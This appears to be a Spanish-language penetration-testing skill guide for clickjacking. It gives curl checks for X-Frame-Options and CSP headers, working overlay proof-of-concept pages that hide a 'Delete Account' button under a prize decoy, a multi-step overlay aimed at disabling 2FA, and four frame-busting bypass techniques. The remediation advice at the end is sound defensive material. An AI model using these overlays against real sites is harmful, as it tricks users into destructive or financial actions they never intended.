---
name: prueba-de-ataque-clickjacking
description: Pruebe aplicaciones web en busca de vulnerabilidades de clickjacking evaluando los controles de incrustación de marcos y elaborando ataques de superposición de prueba de concepto durante evaluaciones de seguridad autorizadas.
domain: cybersecurity
subdomain: web-application-security
tags:
- pruebas-de-penetracion
- clickjacking
- ui-redressing
- seguridad-web
- owasp
- x-frame-options
atlas_techniques:
- AML.T0024
- AML.T0035
nist_ai_rmf:
- MEASURE-2.8
- MAP-5.1
nist_csf:
- PR.PS-01
- ID.RA-01
- PR.DS-10
- DE.CM-01
mitre_attack:
- T1190
- T1059.007
- T1505.003
- T1083
---

# Prueba de ataque clickjacking

## Cuándo utilizarlo

- Durante pruebas de penetración autorizadas al evaluar vulnerabilidades de manipulación de interfaz (UI redressing).
- Al comprobar si acciones sensibles (eliminar cuenta, transferir fondos, cambiar ajustes) pueden ejecutarse mediante clickjacking.
- Para evaluar la eficacia de `X-Frame-Options` y de la directiva `frame-ancestors` de Content-Security-Policy.
- Al evaluar aplicaciones que procesan acciones de un solo clic sin confirmación adicional.
- Durante auditorías de seguridad de aplicaciones que manejan transacciones financieras o gestión de cuentas.

## Requisitos previos

- **Autorización**: acuerdo escrito de pruebas de penetración para el objetivo.
- **Navegador web**: navegador moderno para probar la incrustación en iframes.
- **Servidor web local**: `http.server` de Python o similar para alojar páginas PoC.
- **Burp Suite**: para examinar encabezados de respuesta.
- **Conocimientos de HTML/CSS**: para crear páginas de superposición de clickjacking.
- **curl**: para verificar los encabezados de encuadre en las páginas de destino.

> **Aviso legal:** Esta habilidad es solo para pruebas de seguridad autorizadas y fines educativos. El uso no autorizado contra sistemas que no sean de su propiedad o para los cuales no tenga permiso escrito es ilegal y puede violar las leyes sobre fraude informático.

## Flujo de trabajo

### Paso 1: Comprobar las protecciones contra incrustación en marcos

Examine los encabezados de respuesta en busca de defensas contra clickjacking.

```bash
# Check X-Frame-Options header
curl -s -I "https://target.example.com/" | grep -i "x-frame-options"
# Expected values:
# X-Frame-Options: DENY (blocks all framing)
# X-Frame-Options: SAMEORIGIN (allows same-origin framing)
# X-Frame-Options: ALLOW-FROM https://trusted.com (deprecated, limited support)

# Check Content-Security-Policy frame-ancestors directive
curl -s -I "https://target.example.com/" | grep -i "content-security-policy"
# Look for: frame-ancestors 'none' or frame-ancestors 'self'
# frame-ancestors 'none' = equivalent to DENY
# frame-ancestors 'self' = equivalent to SAMEORIGIN

# Test multiple sensitive pages
for page in / /account/settings /account/delete /transfer \
  /admin/dashboard /change-password /change-email; do
  echo -n "$page: "
  headers=$(curl -s -I "https://target.example.com$page")
  xfo=$(echo "$headers" | grep -i "x-frame-options" | tr -d '\r')
  csp=$(echo "$headers" | grep -i "content-security-policy" | grep -o "frame-ancestors[^;]*" | tr -d '\r')
  if [ -z "$xfo" ] && [ -z "$csp" ]; then
    echo "NO PROTECTION"
  else
    echo "${xfo:-none} | ${csp:-none}"
  fi
done

# Check if JavaScript frame-busting is used (weak protection)
curl -s "https://target.example.com/" | grep -i "top.location\|parent.location\|frameElement"
```

### Paso 2: Probar la incrustación básica en iframe

Intente incrustar la página de destino en un iframe para confirmar la vulnerabilidad.

```html
<!-- basic-frame-test.html -->
<html>
<head><title>Clickjacking Frame Test</title></head>
<body>
<h1>Frame Embedding Test</h1>
<p>If the target page loads below, it is vulnerable to clickjacking.</p>

<!-- Test basic framing -->
<iframe src="https://target.example.com/account/settings"
        width="800" height="600"
        style="border: 2px solid red;">
</iframe>

<p>If you see "Refused to display" in console or blank iframe,
   the page has frame protection.</p>
</body>
</html>
```

```bash
# Host the test page
cd /tmp
cat > frame-test.html << 'EOF'
<html>
<body>
<h1>Clickjacking Test</h1>
<iframe src="https://target.example.com/account/settings"
        width="800" height="600"></iframe>
</body>
</html>
EOF
python3 -m http.server 8888
# Open http://localhost:8888/frame-test.html in browser
# Check browser console for framing errors
```

### Paso 3: Elaborar la prueba de concepto de clickjacking

Construya un ataque de superposición que engañe a los usuarios para hacer clic en elementos ocultos.

```html
<!-- clickjacking-poc.html -->
<html>
<head>
<title>Win a Prize!</title>
<style>
  body {
    margin: 0;
    padding: 0;
    font-family: Arial, sans-serif;
  }

  /* Invisible iframe containing target page */
  #target-frame {
    position: absolute;
    top: 0;
    left: 0;
    width: 100%;
    height: 100%;
    opacity: 0.0001;  /* Nearly invisible */
    z-index: 2;       /* On top of decoy */
    border: none;
  }

  /* Decoy content that tricks the user */
  #decoy {
    position: absolute;
    top: 0;
    left: 0;
    width: 100%;
    height: 100%;
    z-index: 1;
    background: white;
  }

  /* Position the "Click here" button exactly over the target's
     sensitive button (adjust top/left values based on target layout) */
  #click-bait {
    position: absolute;
    top: 350px;    /* Align with target's "Delete Account" button */
    left: 400px;   /* Align horizontally */
    padding: 15px 30px;
    background: #4CAF50;
    color: white;
    font-size: 18px;
    cursor: pointer;
    border: none;
    border-radius: 5px;
  }
</style>
</head>
<body>

<!-- Decoy content visible to the user -->
<div id="decoy">
  <h1 style="text-align:center; margin-top:100px;">
    Congratulations! You Won!
  </h1>
  <p style="text-align:center;">
    Click the button below to claim your prize
  </p>
  <button id="click-bait">CLAIM PRIZE</button>
</div>

<!-- Hidden iframe with target's sensitive action -->
<iframe id="target-frame"
  src="https://target.example.com/account/delete"
  scrolling="no">
</iframe>

</body>
</html>
```

### Paso 4: Crear un ataque de clickjacking de varios pasos

Para acciones que requieren múltiples clics, cree una superposición de varios pasos.

```html
<!-- multi-step-clickjacking.html -->
<html>
<head>
<title>Complete Survey</title>
<style>
  #target-frame {
    position: absolute;
    width: 100%;
    height: 100%;
    opacity: 0.0001;
    z-index: 2;
    border: none;
  }
  #step-container {
    text-align: center;
    margin-top: 200px;
    z-index: 1;
    position: relative;
  }
  .step { display: none; }
  .step.active { display: block; }
  .btn {
    padding: 15px 40px;
    font-size: 18px;
    background: #2196F3;
    color: white;
    border: none;
    cursor: pointer;
    margin-top: 20px;
  }
</style>
</head>
<body>

<div id="step-container">
  <!-- Step 1: Click aligns with "Settings" link on target -->
  <div class="step active" id="step1">
    <h2>Step 1: Select your reward</h2>
    <button class="btn" onclick="nextStep()"
      style="position:absolute; top:200px; left:300px;">
      Gold Package
    </button>
  </div>

  <!-- Step 2: Click aligns with "Delete Account" button -->
  <div class="step" id="step2">
    <h2>Step 2: Confirm your choice</h2>
    <button class="btn" onclick="nextStep()"
      style="position:absolute; top:350px; left:400px;">
      Confirm
    </button>
  </div>

  <!-- Step 3: Click aligns with "Yes, I'm sure" confirmation -->
  <div class="step" id="step3">
    <h2>Step 3: Claim reward!</h2>
    <button class="btn"
      style="position:absolute; top:400px; left:450px;">
      Claim Now!
    </button>
  </div>
</div>

<iframe id="target-frame"
  src="https://target.example.com/account/settings">
</iframe>

<script>
var currentStep = 1;
function nextStep() {
  document.getElementById('step' + currentStep).classList.remove('active');
  currentStep++;
  document.getElementById('step' + currentStep).classList.add('active');
  // Optionally change iframe src for multi-page flows
}
</script>
</body>
</html>
```

### Paso 5: Probar técnicas de evasión de frame-busting

Si se utiliza protección de marcos basada en JavaScript, intente eludirla.

```html
<!-- Bypass frame-busting JavaScript -->

<!-- Technique 1: sandbox attribute blocks top-level navigation -->
<iframe src="https://target.example.com/account/settings"
  sandbox="allow-scripts allow-forms allow-same-origin"
  width="800" height="600">
</iframe>
<!-- sandbox without allow-top-navigation prevents frame-busting -->

<!-- Technique 2: Double framing -->
<!-- If target checks: if (top !== self) top.location = self.location -->
<!-- Frame the page through an intermediate page that also frames -->
<iframe src="intermediate.html" width="800" height="600"></iframe>
<!-- intermediate.html contains: <iframe src="https://target.example.com/..."> -->

<!-- Technique 3: Intercept onbeforeunload -->
<script>
window.onbeforeunload = function() {
  return "Are you sure?";  // Prevents navigation away
};
</script>
<iframe src="https://target.example.com/account/settings"
  width="800" height="600">
</iframe>

<!-- Technique 4: Using data: URI or about:blank -->
<iframe id="f" src="about:blank" width="800" height="600"></iframe>
<script>
var iframe = document.getElementById('f');
iframe.contentDocument.write(
  '<iframe src="https://target.example.com/account/settings" width="100%" height="100%"></iframe>'
);
</script>
```

### Paso 6: Validar el impacto y documentar el hallazgo

Confirme que el clickjacking produce un impacto significativo.

```bash
# Host the PoC and test the attack flow
cd /tmp
python3 -m http.server 8888

# Testing steps:
# 1. Log in to target.example.com in the browser
# 2. Open http://localhost:8888/clickjacking-poc.html
# 3. Click the decoy button
# 4. Verify the sensitive action was performed on the target

# For report: adjust iframe opacity to show overlap
# Change opacity from 0.0001 to 0.5 for screenshot evidence
# This shows the target page visible behind the decoy content

# Document which sensitive actions are vulnerable:
# - Account deletion
# - Password/email change
# - Fund transfer
# - Permission/role changes
# - Enabling/disabling security features
```

## Conceptos clave

| Concepto | Descripción |
|----------|-------------|
| **Clickjacking** | Ataque de manipulación de interfaz (UI redressing) que engaña a los usuarios para hacer clic en elementos ocultos mediante contenido señuelo superpuesto. |
| **X-Frame-Options** | Encabezado HTTP que controla si una página puede incrustarse en iframes (`DENY`, `SAMEORIGIN`). |
| **frame-ancestors** | Directiva CSP que especifica los orígenes padres válidos para la incrustación en iframes (reemplaza a `X-Frame-Options`). |
| **Frame Busting** | Defensa basada en JavaScript que intenta salir de los iframes (fácilmente eludible). |
| **Likejacking** | Variante de clickjacking dirigida a botones de "Me gusta" o "Compartir" en redes sociales. |
| **Cursorjacking** | Variante que utiliza CSS para desplazar el cursor visible respecto a la posición real del clic. |
| **Clickjacking de varios pasos** | Ataque que requiere múltiples clics, cambiando el contenido señuelo en cada paso. |

## Herramientas y sistemas

| Herramienta | Propósito |
|-------------|-----------|
| **Burp Suite Professional** | Examinar encabezados `X-Frame-Options` y CSP en las respuestas. |
| **Clickjack Tester (navegador)** | Herramienta de navegador para probar la incrustación en iframes. |
| **DevTools del navegador** | Inspeccionar el comportamiento de incrustación de marcos y errores de consola. |
| **Python http.server** | Alojar páginas PoC de clickjacking localmente. |
| **OWASP ZAP** | Detección automatizada de encabezados antimarco faltantes. |
| **securityheaders.com** | Escáner en línea para detectar encabezados de seguridad ausentes. |

## Escenarios comunes

### Escenario 1: Eliminación de cuenta mediante clickjacking
La página de eliminación de cuenta en `/account/delete` no tiene el encabezado `X-Frame-Options`. Un atacante crea una página con un botón "Gana un premio" posicionado sobre el botón "Eliminar mi cuenta" en un iframe transparente.

### Escenario 2: Transferencia de fondos en un clic
Una aplicación bancaria realiza transferencias mediante un solo clic en un formulario precargado. Sin protección de marcos, el atacante incrusta la página de transferencia en un iframe y superpone un botón señuelo "Jugar".

### Escenario 3: Desactivación de 2FA mediante clickjacking de varios pasos
Desactivar la autenticación de dos factores requiere dos clics (enlace de configuración y luego botón de desactivar). Una PoC de clickjacking de varios pasos guía a la víctima a través de dos clics señuelo alineados con los botones reales.

### Escenario 4: Clickjacking de autorización OAuth
Una pantalla de consentimiento OAuth permite el encuadre. El atacante incrusta la página de consentimiento y engaña a la víctima para hacer clic en "Autorizar", otorgando acceso a la aplicación del atacante a la cuenta de la víctima.

## Formato de salida

```
## Clickjacking Vulnerability Finding

**Vulnerability**: Clickjacking - Missing Frame Embedding Protection
**Severity**: Medium (CVSS 6.1)
**Location**: /account/settings, /account/delete, /transfer
**OWASP Category**: A04:2021 - Insecure Design

### Headers Analysis
| Page | X-Frame-Options | CSP frame-ancestors | Vulnerable |
|------|----------------|--------------------|-|
| / | Not set | Not set | Yes |
| /account/settings | Not set | Not set | Yes |
| /account/delete | Not set | Not set | Yes |
| /transfer | Not set | Not set | Yes |
| /login | SAMEORIGIN | - | No |

### Sensitive Actions Exploitable
1. Account deletion (single click, no re-authentication)
2. Email change (single click, no confirmation)
3. 2FA disable (two clicks, multi-step PoC)
4. Fund transfer (pre-filled form, single click)

### Impact
- Account takeover via email change clickjacking
- Account destruction via delete clickjacking
- Financial loss via transfer clickjacking
- Security downgrade via 2FA disable clickjacking

### Recommendation
1. Add `Content-Security-Policy: frame-ancestors 'none'` to all pages
2. Set `X-Frame-Options: DENY` as fallback for older browsers
3. Require re-authentication for sensitive actions (delete, transfer)
4. Add confirmation dialogs that cannot be pre-filled or auto-submitted
5. Implement SameSite=Strict cookies to reduce session availability in frames
```
